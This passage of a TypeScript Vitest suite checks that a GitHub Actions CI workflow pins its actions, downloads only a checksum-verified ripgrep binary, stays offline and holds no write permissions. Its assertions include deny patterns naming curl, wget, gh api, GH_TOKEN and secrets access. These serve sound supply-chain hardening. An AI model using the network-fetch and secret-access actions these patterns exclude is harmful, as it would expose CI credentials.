    expect(command).toBeTruthy();
    const cases: WorkflowCase[] = [];
    for (const reuseResult of ["success", "skipped", "failure"]) {
      for (const reuseInstallBrowser of ["true", "false", ""]) {
        for (const brw of ["success", "failure", "cancelled", "skipped", ""]) {
          for (const fixtureResult of ["success", "failure", "cancelled", "skipped", ""]) {
            for (const runBrowser of ["true", "false", ""]) {
              const env = {
                REUSE_RESULT: reuseResult,
                REUSE: "false",
                REUSE_INSTALL_PROOF: "false",
                REUSE_INSTALL_BROWSER: reuseInstallBrowser,
                PACK_RESULT: "success",
                PACKAGE_RESULT: "success",
                STARTER_RESULT: "success",
                BROWSER_RESULT: brw,
                FIXTURE_RESULT: fixtureResult,
                FRESH_STORE_RESULT: "success",
                RUN_PACKAGE_GATES: "true",
                RUN_BROWSER: runBrowser,
              };
              const browserReused = reuseResult === "success" && reuseInstallBrowser === "true";
              const proved = (status: string) => status === "success" || ((runBrowser === "false" || browserReused) && status === "skipped");
              cases.push({ env, pass: proved(brw) && proved(fixtureResult) });
            }
          }
        }
      }
    }
    await expectWorkflowCases(command!, cases);
  }, 15_000);
  it("transfers only public verified packs with pinned official artifact actions", () => {
    const pack = workflowJob("install-pack"), packages = workflowJob("install-packages"), starter = workflowJob("install-starter"), browser = workflowJob("install-browser"), matrix = workflowJob("lookup-matrix");
    const fixture = workflowJob("install-fixture"), freshStore = workflowJob("install-fresh-store");
    for (const job of [starter, browser, fixture, freshStore]) expect(job).toContain("run: npm ci --ignore-scripts --prefer-offline --no-audit --fund=false");
    const upload = pack.split("      - name: Share verified candidate packages\n")[1]!;
    expect(upload).toContain("if: needs.scope-gate.outputs.run_install_pack != 'false'");
    expect(upload).toContain("uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9");
    expect(upload).toContain("name: install-packages\n");
    expect(upload).toContain("path: |\n            ${{ runner.temp }}/package-gates/packages-manifest.json\n            ${{ runner.temp }}/package-gates/*.tgz\n");
    expect(upload).toContain("if-no-files-found: error\n          retention-days: 1");
    for (const consumer of [packages, starter, browser, fixture, freshStore, matrix]) {
      expect(consumer).toContain("uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333");
      expect(consumer).toContain("name: install-packages\n          path: ${{ runner.temp }}/package-gates");
      expect(consumer).not.toContain("upload-artifact");
    }
    for (const consumer of [starter, browser, fixture, freshStore]) expect(consumer).not.toMatch(/packages:check|required-package-gates/u);
    expect(matrix).not.toMatch(/packages:check|required-package-gates/u);
    expect(matrix).toContain('node scripts/agent-context/evaluate.mjs "$consumer"');
    expect(matrix).toContain("npm install --offline --registry=http://127.0.0.1:9 ");
    // The only download outside npm is the pinned ripgrep asset, fetched anonymously with no token and refused before use unless its SHA-256 matches.
    const ripgrepUrl = "https://github.com/BurntSushi/ripgrep/releases/download/16.0.0/ripgrep-16.0.0-x86_64-unknown-linux-musl.tar.gz";
    const [beforeRipgrep, ripgrepTail] = matrix.split("      - name: Install checksum-verified ripgrep 16.0.0\n        run: |\n");
    const ripgrepStep = ripgrepTail?.split("\n      - name: ")[0] ?? "";
    const outsideRipgrep = beforeRipgrep + (ripgrepTail?.slice(ripgrepStep.length) ?? "");
    expect(matrix).toContain("    runs-on: ubuntu-24.04\n    timeout-minutes: 6\n    permissions:\n      contents: read\n      actions: read\n    steps:\n");
    expect(ripgrepStep).toContain('test "$(uname -m)" = "x86_64" || { echo "::error::');
    expect(ripgrepStep).toContain(' --strip-components=1 ripgrep-16.0.0-x86_64-unknown-linux-musl/rg\n');
    expect(ripgrepStep).toContain(`curl --proto '=https' --tlsv1.2 --fail --retry 3 --retry-all-errors --silent --show-error --location --output "$archive" \\\n            ${ripgrepUrl}\n`);
    expect(ripgrepStep).toContain('echo "54268ab4643c00a290a29b0086066d64b3f56236dd805ec64629a86f9bd29fd0  $archive" | sha256sum --check --strict \\\n            || { echo "::error::');
    expect(ripgrepStep.indexOf("sha256sum --check --strict")).toBeLessThan(ripgrepStep.indexOf("tar -xzf"));
    // Release binaries print "ripgrep 16.0.0 (rev <hex>)"; the step runs in GitHub's default bash, so it uses a bash regex.
    const versionCheck = "rg_version_pattern='^ripgrep 16\\.0\\.0( \\(rev [0-9a-f]+\\))?$'\n          [[ \"$rg_version\" =~ $rg_version_pattern ]] || { echo \"::error::";
    expect(ripgrepStep).toContain('rg_version="$("$install_dir/rg" --version | head -n 1)"\n          ' + versionCheck);
    expect(matrix).not.toMatch(/\n {6}shell:/u);
    // Every refusal in the step stops it: the architecture, checksum and version checks each end in exit 1.
    const ripgrepLines = ripgrepStep.split("\n");
    const failBranches = [
      ripgrepLines.find((line) => line.startsWith('          test "$(uname -m)" = "x86_64" || {')),
      ripgrepLines[ripgrepLines.findIndex((line) => line.includes("sha256sum --check --strict")) + 1],
      ripgrepLines.find((line) => line.startsWith('          [[ "$rg_version" =~ $rg_version_pattern ]] || {')),
    ];
    for (const branch of failBranches) expect(branch).toMatch(/\|\| \{ echo "::error::[^"]+"; exit 1; \}$/u);
    const versionSnippet = ripgrepLines.filter((line) => line.startsWith("          rg_version_pattern=") || line.startsWith('          [[ "$rg_version" =~ ')).join("\n");
    const acceptsVersion = (line: string) => spawnSync("bash", ["-e", "-c", `rg_version="$1"\n${versionSnippet}\necho accepted`, "bash", line], { encoding: "utf8", timeout: 10_000 });
    for (const line of ["ripgrep 16.0.0", "ripgrep 16.0.0 (rev 4649aa9700)"]) expect(acceptsVersion(line)).toMatchObject({ status: 0, stdout: "accepted\n" });
    for (const line of ["ripgrep 16.0.01", "ripgrep 16.0.0-beta", "ripgrep 16.0.0 (rev )", "ripgrep 16.0.0 (rev xyz)", "ripgrep 16.0.0 (rev 4649aa9700) ", "ripgrep 15.1.0", ""]) {
      const result = acceptsVersion(line);
      expect(result.status).toBe(1);
      expect(result.stdout).toContain("::error::extracted rg reports");
      expect(result.stdout).not.toContain("accepted");
    }
    expect(ripgrepStep.indexOf("tar -xzf")).toBeLessThan(ripgrepStep.indexOf(versionCheck));
    expect(ripgrepStep.indexOf(versionCheck)).toBeLessThan(ripgrepStep.indexOf('>> "$GITHUB_PATH"'));
    expect(ripgrepStep.match(/curl /gu)).toHaveLength(1);
    expect([...ripgrepStep.matchAll(/https?:\/\/\S+/gu)].map((match) => match[0])).toEqual([ripgrepUrl]);
    expect(ripgrepStep).not.toMatch(/apt-get|wget |gh api|GH_TOKEN|github\.token|secrets\.|\$\{\{/u);
    expect(outsideRipgrep).not.toMatch(/apt-get|apt install|curl |wget |gh api|https:\/\/|secrets\.|GH_TOKEN|github\.token|write/u);
    // The only plain-HTTP text outside the ripgrep step is the unreachable offline registry.
    expect(outsideRipgrep.replace("--registry=http://127.0.0.1:9 ", "")).not.toContain("http://");
    expect(outsideRipgrep).toContain('test "$(command -v rg)" = "$RUNNER_TEMP/ripgrep/rg"');
    expect(browser).toContain('--manifest "$RUNNER_TEMP/package-gates/packages-manifest.json" --expected-commit "$(git rev-parse HEAD)" --groups "$BROWSER_GROUPS"');
    expect(browser).not.toContain("--tier fixture");
    expect(starter).toContain("name: install-starter (${{ matrix.part }})\n");
    expect(starter).toContain(`    strategy:\n      fail-fast: false\n      matrix:\n        part: [${STARTER_PROOF_PARTS.join(", ")}]\n`);
    expect(starter).toContain("          STARTER_PART: ${{ matrix.part }}\n");
    expect(workflowCommands(starter).at(-1)).toMatch(/harness\.ts --starter-only --part "\$STARTER_PART"$/u);
    expect(fixture).toContain("name: install-fixture (${{ matrix.part }})\n");
    expect(fixture).toContain("    strategy:\n      fail-fast: false\n      matrix:\n        part: [managed, owned]\n");
    expect(fixture).toContain("          FIXTURE_PART: ${{ matrix.part }}\n");
    expect(workflowCommands(fixture).at(-1)).toBe('node --experimental-strip-types scripts/starter-browser-ci.mjs --manifest "$RUNNER_TEMP/package-gates/packages-manifest.json" --expected-commit "$(git rev-parse HEAD)" --tier fixture --fixture-part "$FIXTURE_PART"');
  });
  it("runs package proof, root shards and database diagnostics independently", () => {
    expect(workflowJob("test-prep")).toContain("    needs: [reuse-gate, scope-gate]\n");
    for (const name of ["install-pack", "pgtap"]) expect(workflowJob(name)).toContain("    needs: [reuse-gate, scope-gate]\n");
    for (const name of ["install-packages", "install-starter", "install-fresh-store", "lookup-matrix"]) expect(workflowJob(name)).toContain("    needs: [install-pack]\n");
    for (const name of ["install-browser", "install-fixture"]) expect(workflowJob(name)).toContain("    needs: [reuse-gate, install-pack]\n");
    expect(workflowJob("test-full-shard")).toContain("    needs: [reuse-gate, test-prep]\n");
    for (const [name, timeoutMinutes] of [
      ["install-pack", 5],
      ["install-packages", 25],
      ["install-starter", 20],
      ["install-browser", "${{ matrix.groups == '6' && 22 || matrix.groups == '7,8' && 15 || 12 }}"],
      ["install-fixture", 20],
      ["install-fresh-store", 12],
      ["test-prep", 10],
      ["test-full-shard", 35],
    ] as const) {
      const job = workflowJob(name);
      expect(job).toContain(`    runs-on: ubuntu-24.04-arm\n    timeout-minutes: ${timeoutMinutes}\n`);
      expect(job).toContain("      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7\n        with:\n          persist-credentials: false\n");
      expect(job).toContain("      - uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1 # v7.1.0\n        with:\n          node-version: 24.24.0\n          cache: npm\n");
      // Only the public recipe catalogue is checked out at another ref: one exact commit in its own path, without credentials.
      const recipes = [...job.matchAll(/^ {6}- name: Check out recipes with \.(ts|js) imports\n {8}uses: actions\/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7\n {8}with:\n {10}repository: openlup\/recipes\n {10}ref: [a-f0-9]{40}\n {10}path: \.context\/recipes-\1\n {10}persist-credentials: false\n/gmu)];
      expect(recipes.map(([, imports]) => imports)).toEqual(name === "install-fresh-store" ? ["ts", "js"] : []);
      const withoutRecipes = recipes.reduce((text, [step]) => text.replace(step, ""), job);
      // Quotes, flow maps and letter case must not hide a second checkout or another ref.
      expect(withoutRecipes.match(/actions\/checkout/giu)).toHaveLength(1);
      expect(withoutRecipes).not.toMatch(/(?:^|[\s{,"'])ref["']?\s*:/imu);
      const unconditionalPrGroup = withoutRecipes
        .replace(/^ {8}if: (?:needs\.scope-gate\.outputs\.run_install_pack != 'false'|needs\.install-pack\.outputs\.run_reference_build != 'false' \|\| needs\.install-pack\.outputs\.run_package_gates != 'false'|needs\.install-pack\.outputs\.run_(?:reference_build|package_gates) != 'false'|always\(\) && steps\.postgres\.outcome != 'skipped')\n/gmu, "")
        .replace(/( {6}- name: Upload shard Vitest duration telemetry\n) {8}if: always\(\)\n( {8}uses: actions\/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7\.0\.2\n {8}with:\n {10}name: vitest-durations-\$\{\{ matrix\.shard \}\}\n)/u, "$1$2");
      expect(unconditionalPrGroup).not.toMatch(/^ {6}(?:- | {2})if:|continue-on-error/mu);
      expect(job.indexOf("      - name: Assert Node and npm contract\n")).toBeGreaterThan(0);
      expect(job.indexOf("      - run: npm ci")).toBeGreaterThan(job.indexOf("      - name: Assert Node and npm contract\n"));
    }
    expect(workflowJob("test-full-shard")).toContain("          fetch-depth: 0\n");
    const packages = workflowJob("install-packages");
    const freshStore = workflowJob("install-fresh-store");
    expect(packages).not.toMatch(/services:|job\.services|fresh-store-proof/u);
    expect(freshStore).toContain("      - name: A fresh store survives a real change\n        timeout-minutes: 8\n        env:\n"
      + "          OPENLUP_RECIPES_TS: ${{ github.workspace }}/.context/recipes-ts\n          OPENLUP_RECIPES_JS: ${{ github.workspace }}/.context/recipes-js\n"
      + "        run: node --experimental-strip-types scripts/packages/fresh-store-proof.ts ");
    expect(packages).toContain('image.sources = image.sources.slice(0, 1); console.log(await pullWithRetry(image))');
    expect(packages).toContain('docker run --pull=never --detach --name install-proof-postgres');
    expect(packages).toContain("OPENLUP_PROOF_SERVICE_CONTAINER: ${{ steps.postgres.outputs.container }}");
    expect(packages).toContain("OPENLUP_PROOF_SERVICE_PORT: ${{ steps.postgres.outputs.port }}");
    expect(packages).toContain("if: always() && steps.postgres.outcome != 'skipped'");
    expect(packages).toContain("run: docker rm --force install-proof-postgres");
    expect(workflowJob("test")).not.toMatch(/services:|OPENLUP_PROOF_SERVICE_/u);
    // Stock PostgreSQL with the managed-compat adapter needs no CLI and no npm dependencies.
    expect(workflowCommands(workflowJob("pgtap"))).toEqual(['echo "$GH_TOKEN" | docker login ghcr.io -u "$GH_ACTOR" --password-stdin', "node scripts/public-ci-pgtap.mjs"]);

    expect(workflowCommands(workflowJob("self-check"))).toEqual([
      "npm run oss:published-tree -- --policy", "npm run oss:published-tree -- --inventory",
      "node scripts/agent-context/repo-inventory-check.mjs",
      "node --experimental-strip-types packages/ui/smoke/neutrality.ts",
      'node scripts/public-ci-neutrality.mjs --base-commit "$NEUTRALITY_BASE_COMMIT"',
      "node scripts/packages/starter-carrier-digests.mjs --check",
      "node --experimental-strip-types scripts/packages/starter-carrier.ts check-tagged",
      'node --experimental-strip-types scripts/packages/starter-carrier.ts verify-published-pairs --base "$CARRIER_BASE_COMMIT"',
    ]);
  });
  it("binds every current publishable package to an actual required build/API/consumer route", async () => {
    const inventory = readFileSync(join(ROOT, "config/openlup-packages.json"), "utf8");
    assertPublishedPackageRoutes(inventory);
    const core = JSON.parse(readFileSync(join(ROOT, "packages/core/package.json"), "utf8"));
    for (const step of ["test:coverage", "typecheck:smoke", "api:check", "docs:check", "release:check", "test:consumer"]) expect(core.scripts.ci).toContain(`npm run ${step}`);
    // Preserve every mechanical obligation once; absolute audit belongs to publication.
    expect(core.scripts["ci:required"].split(" && ")).toEqual(core.scripts.ci.split(" && ")
      .filter((command: string) => command !== "npm run api:check")
      .map((command: string) => command === "npm run release:check" ? "npm run release:admission" : command));
    for (const directory of ["packages/outbox", "packages/platform"]) expect(JSON.parse(readFileSync(join(ROOT, directory, "package.json"), "utf8")).scripts["ci:required"]).toBe("npm run test:coverage && npm run test:consumer");
    const { createVitest } = await import("vitest/node");
    // Clear any ambient CI shard exclusion file so root discovery proves the unscoped config collects packages/outbox.
    vi.stubEnv("OPENLUP_VITEST_EXCLUDE_FILE", "");
    let root: Awaited<ReturnType<typeof createVitest>> | undefined;
    try {
      root = await createVitest("test", { root: ROOT, watch: false });
      const selected = await root.globTestSpecifications(["packages/outbox"]);
      expect(selected.some(({ moduleId }) => moduleId.endsWith("packages/outbox/test/packageContract.test.ts"))).toBe(true);
      expect((await root.globTestSpecifications(["packages/core"])).length).toBe(0);
    } finally {
      await root?.close();
      vi.unstubAllEnvs();
    }
    const standalone = await createVitest("test", { root: join(ROOT, "packages/core"), config: join(ROOT, "packages/core/vitest.config.ts"), watch: false });
    try {
      const files = (await standalone.globTestSpecifications()).map(({ moduleId }) => moduleId);
      expect(files.some((path) => path.endsWith("smoke/readinessStandalone.test.ts"))).toBe(true);
      expect(files.some((path) => path.endsWith("test/consumerTooling.test.ts"))).toBe(true);
    } finally { await standalone.close(); }
    expect(() => assertPublishedPackageRoutes(inventory, workflow.replace("scripts/packages/required-package-gates.ts", "scripts/packages/missing-gates.ts"))).toThrow();
  }, 30_000);
  it("passes full, sharded and focused argv to Vitest unchanged and propagates failure", () => {
    const scratch = join(ROOT, ".context/scratch");
    mkdirSync(scratch, { recursive: true });
    const directory = mkdtempSync(join(scratch, "public-test-argv-"));
    const binary = join(directory, "vitest"), log = join(directory, "argv.json");
    try {
      writeFileSync(join(directory, "package.json"), '{"type":"commonjs"}\n');
      writeFileSync(binary, `#!${process.execPath}\nconst environment = Reflect.get(process, 'env'); require('node:fs').writeFileSync(environment.PUBLIC_TEST_ARGV_LOG, JSON.stringify(process.argv.slice(2))); process.exit(Number(environment.PUBLIC_TEST_EXIT));\n`);
      chmodSync(binary, 0o755);
      const run = (args: string[], code: number, ci = "true") => spawnSync(process.execPath, [join(ROOT, "scripts/run-vitest.mjs"), ...args], {
        cwd: directory, encoding: "utf8", timeout: 10_000,
        env: { PATH: directory, CI: ci, PUBLIC_TEST_ARGV_LOG: log, PUBLIC_TEST_EXIT: String(code) },
      });
      const full = run(["run"], 0);
      expect(full.error).toBeUndefined();
      expect(full.status).toBe(0);
      expect(JSON.parse(readFileSync(log, "utf8"))).toEqual(["run"]);
      for (const shard of [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]) {
        const args = ["run", `--shard=${shard}/10`];
        const result = run(args, 29);
        expect(result.error).toBeUndefined();
        expect(result.status).toBe(29);
        expect(JSON.parse(readFileSync(log, "utf8"))).toEqual(args);
      }
      const additional = "server/runtime/public-reference src/pages/account/v2/subscriptions/modals/RescheduleModal.test.tsx scripts/oss-published-tree-check.test.ts scripts/documentation-cli.test.ts scripts/ast-grep/check-filewide-ignore.test.ts scripts/ast-grep/rule-tests/portable-no-industry-contracts.test.ts scripts/public-ci-neutrality.test.ts".split(" ");
      const combined = run(["run", ...additional], 29);
      expect(combined.error).toBeUndefined();
      expect(combined.status).toBe(29);
      expect(JSON.parse(readFileSync(log, "utf8"))).toEqual(["run", ...additional]);
      // An unbrokered public checkout has no ai-resource-gate.sh helper.
      for (const code of [0, 29]) {
        const args = ["run", "--coverage", "server/example.test.ts", "--maxWorkers=1"];
        const local = run(args, code, "false");
        expect(local.error).toBeUndefined();
        expect(local.status).toBe(code);
        expect(JSON.parse(readFileSync(log, "utf8"))).toEqual(args);
      }
      const inherited = spawnSync(process.execPath, [join(ROOT, "scripts/run-vitest.mjs"), 'run', '--coverage'], {
        cwd: directory, encoding: 'utf8', timeout: 10000,
        env: { PATH: directory, AI_RESOURCE_GATE_ACTIVE: '1', AI_RESOURCE_GATE_LANE: 'coverage', PUBLIC_TEST_ARGV_LOG: log, PUBLIC_TEST_EXIT: '0' },
      });
      expect(inherited.status).toBe(0);
      expect(JSON.parse(readFileSync(log, 'utf8'))).toEqual(['run', '--coverage']);
    } finally { rmSync(directory, { recursive: true, force: true }); }
  });
});
const packageManifestPaths = PUBLIC_PACKAGE_EXECUTION_SURFACES.map(({ path }) => path);
const publicRootManifest = () => JSON.stringify({ workspaces: (JSON.parse(readFileSync(join(ROOT, "package.json"), "utf8")) as { workspaces?: string[] }).workspaces, scripts: Object.fromEntries(PUBLIC_PACKAGE_COMMANDS.map(({ name, command }) => [name, command])) });
function writePackageManifests(root: string): void {
  for (const path of packageManifestPaths) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), path === "package.json" ? publicRootManifest() : readFileSync(join(ROOT, path)));
  }
}

describe("the workflow source/public marker", () => {
  it("uses trusted repository metadata instead of a checkout-controlled sentinel", () => {
    expect(workflow).toContain("github.event.repository.private");
    expect(workflow).not.toMatch(/\[\s+-e\s+[^\]]+\]/u);
  });
});

describe("what the workflow may not contain", () => {
  it("names no product and no provider, in any form", () => {
    expect(carriesPrivateOperationalCoordinate(workflow)).toBe(false);
    // The public name is settled, but generic automation still must not carry product identity;
    // the published package scope is the canonical source and must not spread into workflow YAML.
    const scope = (JSON.parse(readFileSync(join(ROOT, "package.json"), "utf8")) as { workspaces?: string[] }).workspaces ?? [];
    const packageName = (JSON.parse(readFileSync(join(ROOT, scope[0] ?? "packages/core", "package.json"), "utf8")) as { name?: string }).name ?? "";
    expect(packageName).not.toEqual("");
    expect(workflow).not.toContain(packageName.split("/")[0]);
  });

  it("declares no trigger that would register it as a scheduled or dispatched entrypoint", () => {
    for (const trigger of ["schedule:", "workflow_dispatch:", "repository_dispatch:"]) expect(workflow).not.toContain(trigger);
  });
});

describe("the workflow stays in step with what it claims to run", () => {
  it("allows only expensive main-push and exact-tree merge-group work to reuse verified proof", () => {
    const gate = workflowJob("reuse-gate");
    expect(gate).toContain("    if: ${{ github.event.repository.private == false && (github.event_name == 'push' || github.event_name == 'merge_group') }}\n");
    expect(gate).toContain("    outputs:\n      reuse: ${{ steps.reused.outputs.reuse }}\n      reuse_install_proof: ${{ steps.reused.outputs.reuse_install_proof }}\n      reuse_install_browser: ${{ steps.reused.outputs.reuse_install_browser }}\n      reuse_managed_services: ${{ steps.reused.outputs.reuse_managed_services }}\n      reuse_pgtap: ${{ steps.reused.outputs.reuse_pgtap }}\n      reuse_blob_s3: ${{ steps.reused.outputs.reuse_blob_s3 }}\n");
    expect(gate).toContain("id: reused\n");
    expect(gate).toContain("run: node scripts/public-ci-reuse.mjs\n");
    expect(gate).toContain("fetch-depth: 0\n");
    expect(gate).toContain("pull-requests: read\n");
    const scopeGate = workflowJob("scope-gate");
    expect(scopeGate).toContain("run: node scripts/public-ci-reuse.mjs --write-pr-tree \"$RUNNER_TEMP/pr-tested-tree.json\"\n");
    expect(scopeGate).toContain("name: pr-tested-tree\n");
    expect(workflow.match(/node scripts\/public-ci-reuse\.mjs/gu)).toHaveLength(2);
    const typecheck = workflowJob("typecheck");
    expect(typecheck).not.toContain("scripts/public-ci-reuse.mjs");
    const typecheckSteps = typecheck.split(/(?=^ {6}- )/mu).filter(step => step.startsWith("      - "));
    let contractSeen = false;
    for (const step of typecheckSteps) {
      if (step.startsWith("      - name: Assert Node and npm contract")) { contractSeen = true; continue; }
      if (contractSeen) expect(step).toContain("if: needs.reuse-gate.outputs.reuse != 'true'");
    }
    expect(contractSeen).toBe(true);
    for (const name of ["install-pack", "test-prep", "test-full-shard", "pgtap", "managed-services-leg", "managed-services", "blob-s3"]) {
      const job = workflowJob(name);
      expect(job).not.toContain("scripts/public-ci-reuse.mjs");
      expect(job.split("\n").find(line => line.startsWith("    if:"))).toContain("needs.reuse-gate.outputs.reuse != 'true'");
    }
    for (const name of ["install-packages", "install-starter", "install-browser", "install-fixture", "install-fresh-store", "lookup-matrix"]) {
      const job = workflowJob(name);
      expect(job).not.toContain("scripts/public-ci-reuse.mjs");
      expect(job.split("\n").find(line => line.startsWith("    if:"))).toContain("needs.install-pack.result == 'success'");
      expect(job).not.toContain("needs.install-pack.outputs.reuse");
    }
    for (const name of ["install-proof", "test"]) {
      const job = workflowJob(name);
      expect(job).toContain("REUSE_RESULT: ${{ needs.reuse-gate.result }}");
      expect(job).toContain("REUSE: ${{ needs.reuse-gate.outputs.reuse }}");
    }
    for (const name of ["dco", "self-check", "gitleaks", "native-review"]) expect(workflowJob(name)).not.toMatch(/reuse-gate|steps\.reused/u);
  });

  it("runs every required context for main merge groups and retains a distinct run for each pushed SHA", () => {
    expect(workflow).toContain("  merge_group:\n    types: [checks_requested]\n    branches: [main]\n");
    expect(workflow).toContain("group: published-tree-ci-${{ github.event_name }}-${{ github.ref }}-${{ (github.event_name == 'merge_group' || github.event_name == 'push') && github.sha || '' }}");
    expect(workflow).toContain("cancel-in-progress: ${{ github.event_name == 'pull_request' }}");
    const selfCheck = workflow.split("  self-check:\n")[1]?.split("\n  gitleaks:")[0];
    expect(selfCheck).toContain("fetch-depth: 0");
    expect(selfCheck).toContain("run: npm run oss:published-tree -- --policy");
    expect(selfCheck).toContain("run: npm run oss:published-tree -- --inventory");
    expect(selfCheck).toContain("github.event_name == 'push' && github.repository == 'openlup/openlup'");
    expect(selfCheck).toContain("verify-published-pairs --base");
  });
  it("exposes six required contexts, three raw diagnostics and optional native admission with trusted event fences", () => {
    const jobs = [...(workflow.split("\njobs:\n")[1] ?? "").matchAll(/^ {2}([a-z][a-z0-9-]*):$/gm)].map((match) => match[1]);
    expect(jobs).toEqual(["dco", "reuse-gate", "scope-gate", "typecheck", "typecheck-cache-seed", "install-pack", "install-packages", "install-starter", "install-browser", "install-fixture", "install-fresh-store", "lookup-matrix", "install-proof", "test-prep", "test-full-shard", "test", "self-check", "gitleaks", "pgtap", "managed-services-leg", "managed-services", "blob-s3", "native-review"]);
    expect(workflow).not.toContain("needs: applies");
    const predicate = "    if: ${{ github.event.repository.private == false && (github.event_name != 'pull_request' || (github.event.pull_request.draft == false && (github.event.pull_request.user.login != 'dependabot[bot]' || (github.event.action == 'ready_for_review' && github.event.sender.type == 'User')))) }}";
    const reusePredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && ");
    const packPredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_install_proof != 'true' && ");
    const testPrepPredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && ");
    const pgtapPredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_pgtap != 'true' && needs.scope-gate.outputs.run_pgtap != 'false' && ");
    const managedServicesPredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_managed_services != 'true' && needs.scope-gate.outputs.run_managed_services != 'false' && ");
    const blobS3Predicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.scope-gate.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_blob_s3 != 'true' && needs.scope-gate.outputs.run_blob_s3 != 'false' && ");
    const packConsumerPredicate = predicate.replace("${{ ", "${{ !cancelled() && needs.install-pack.result == 'success' && ");
    const packageGatesConsumerPredicate = predicate.replace("${{ ", "${{ !cancelled() && needs.install-pack.result == 'success' && needs.install-pack.outputs.run_package_gates != 'false' && ");
    const browserConsumerPredicate = predicate.replace("${{ ", "${{ !cancelled() && (needs.reuse-gate.result == 'success' || needs.reuse-gate.result == 'skipped') && needs.install-pack.result == 'success' && needs.reuse-gate.outputs.reuse != 'true' && needs.reuse-gate.outputs.reuse_install_browser != 'true' && needs.install-pack.outputs.run_browser != 'false' && ");
    expect(workflow.split("\n").filter((line) => line === predicate)).toHaveLength(4);
    expect(workflow.split("\n").filter((line) => line === packConsumerPredicate)).toHaveLength(1);
    expect(workflow.split("\n").filter((line) => line === packageGatesConsumerPredicate)).toHaveLength(2);
    expect(workflow.split("\n").filter((line) => line === browserConsumerPredicate)).toHaveLength(2);
    expect(workflow.split("\n").filter((line) => line === reusePredicate)).toHaveLength(1);
    expect(workflow.split("\n").filter((line) => line === packPredicate)).toHaveLength(1);
    expect(workflow.split("\n").filter((line) => line === testPrepPredicate)).toHaveLength(1);
    expect(workflow.split("\n").filter((line) => line === pgtapPredicate)).toHaveLength(1);
    expect(workflow.split("\n").filter((line) => line === managedServicesPredicate)).toHaveLength(2);
    expect(workflow.split("\n").filter((line) => line === blobS3Predicate)).toHaveLength(1);
    for (const job of ["dco", "scope-gate", "self-check", "gitleaks"]) expect(workflow).toContain(`  ${job}:\n    name: ${job}\n${predicate}\n`);
    expect(workflow).toContain(`  typecheck:\n    name: typecheck\n    needs: [reuse-gate]\n${reusePredicate}\n`);
    expect(workflow).toContain(`  install-pack:\n    name: install-pack\n    needs: [reuse-gate, scope-gate]\n${packPredicate}\n`);
    expect(workflow).toContain(`  test-prep:\n    name: test-prep\n    needs: [reuse-gate, scope-gate]\n${testPrepPredicate}\n`);
    expect(workflow).toContain(`  pgtap:\n    name: pgtap\n    needs: [reuse-gate, scope-gate]\n${pgtapPredicate}\n`);
    expect(workflow).toContain(`  managed-services-leg:\n    name: managed-services-leg (\${{ matrix.legs }})\n    needs: [reuse-gate, scope-gate]\n${managedServicesPredicate}\n`);
    expect(workflow).toContain(`  managed-services:\n    name: managed-services\n    needs: [reuse-gate, scope-gate, managed-services-leg]\n${managedServicesPredicate}\n`);
    expect(workflow).toContain(`  blob-s3:\n    name: blob-s3\n    needs: [reuse-gate, scope-gate]\n${blobS3Predicate}\n`);
    expect(workflow).toContain("  reuse-gate:\n    name: reuse-gate\n    if: ${{ github.event.repository.private == false && (github.event_name == 'push' || github.event_name == 'merge_group') }}\n");
    expect(workflow.replace("    name: dco", "    name: dco-renamed")).not.toContain(`  dco:\n    name: dco\n${predicate}\n`);
    expect(workflow.replace(predicate, `${predicate.slice(0, -3)} && false }}`)).not.toContain(`  dco:\n    name: dco\n${predicate}\n`);
  });
  it("native admission uses trusted main and refuses every non-success fast mechanical result", () => {
    const admission = workflow.split("  native-review:\n")[1]!;
    const jobIf = admission.split("\n").find((line) => line.startsWith("    if:"))!;
    expect(jobIf).toContain("!cancelled() && needs.dco.result == 'success' && needs.typecheck.result == 'success' && needs.self-check.result == 'success' && needs.gitleaks.result == 'success' && vars.OPENLUP_NATIVE_QUEUE == 'enabled'");
    expect(admission).toContain("github.event.repository.private == false");
    expect(admission).toContain("github.event_name == 'merge_group'");
    expect(admission).toContain("github.event_name == 'pull_request' && github.event.pull_request.base.ref == 'main' && github.event.pull_request.draft == false");
    expect(admission).toContain("github.event.pull_request.user.login != 'dependabot[bot]'");
    expect(admission).toContain("needs: [dco, typecheck, self-check, gitleaks]");
    expect(admission).toContain("timeout-minutes: 15");
    expect(admission).not.toContain("Require six actual mechanical successes");
    expect(admission).toContain("id: toolchain");
    expect(admission).toContain('run: node scripts/agent-review-queue.mjs probe-toolchain || echo "needs_install=true" >> "$GITHUB_OUTPUT"');
    expect(admission).toContain("if: steps.toolchain.outputs.needs_install == 'true'");
    expect(admission).toContain("npm ci --ignore-scripts --prefer-offline --no-audit --no-fund");
    expect(admission).toContain("actions: read\n      issues: read\n      contents: read\n      pull-requests: read");
    expect(admission).not.toMatch(/(?:actions|contents|issues|pull-requests): write/u);
